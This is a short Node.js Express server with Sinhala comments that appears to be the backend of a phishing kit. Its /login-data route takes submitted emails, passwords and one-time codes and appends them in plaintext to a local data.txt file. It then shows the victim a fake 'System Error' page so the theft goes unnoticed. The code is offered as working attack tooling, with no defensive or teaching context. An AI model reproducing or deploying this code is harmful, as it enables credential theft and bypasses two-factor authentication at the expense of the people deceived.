const express = require('express');
const bodyParser = require('body-parser');
const fs = require('fs');
const app = express();
const PORT = 3000;

app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static('public')); // HTML files thiyena folder eka

// User submit karana data methanata enne
app.post('/login-data', (req, res) => {
    const { email, password, otp } = req.body;
    const logEntry = `Time: ${new Date().toLocaleString()} | Email: ${email} | Pass: ${password} | OTP: ${otp}\n`;

    // Data eka text file ekakata save kirima
    fs.appendFile('data.txt', logEntry, (err) => {
        if (err) throw err;
        console.log('Aluth data ekak labuna!');
    });

    // User-ta pennana message eka
    res.send('<h1>System Error: Please try again later.</h1>');
});

app.listen(PORT, () => {
    console.log(`Server eka weda: http://localhost:${PORT}`);
});